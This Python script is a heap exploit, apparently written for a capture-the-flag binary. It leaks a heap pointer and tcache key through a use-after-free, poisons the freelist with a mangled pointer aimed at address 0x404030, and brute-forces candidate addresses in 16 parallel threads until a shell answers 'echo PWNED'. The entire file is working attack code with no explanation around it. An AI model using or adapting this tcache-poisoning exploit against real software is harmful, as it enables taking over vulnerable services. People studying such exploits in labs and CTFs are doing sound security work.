import sys,concurrent.futures
sys.path.insert(0,'.')
from raw import C
from exploit_lib import dump,u64,p64
def test(cand):
    try:
        c=C(); sz=32
        c.add(0,sz,b'A'*sz); c.add(1,sz,b'B'*sz)
        c.delete(0); c.delete(1)
        d0=dump(c.show(0))
        m0=u64(d0); key=u64(d0,8)
        c.edit(1,p64(m0^0x404030)+p64(key))
        c.add(2,sz,b'Z'*sz)
        r=c.add(3,sz,p64(cand)+p64(0))
        if not r: return None
        c.send(b'echo PWNED_%x\n'%cand)
        c.s.settimeout(0.5)
        try: out=c.s.recv(8192)
        except: out=b''
        if b'PWNED' in out:
            return (hex(cand),'SHELL',out[:200])
        return None
    except Exception: return None
if __name__=='__main__':
    start=int(sys.argv[1],0); end=int(sys.argv[2],0); step=int(sys.argv[3],0)
    with concurrent.futures.ThreadPoolExecutor(max_workers=16) as ex:
        for r in ex.map(test,range(start,end,step)):
            if r: print(r,flush=True)
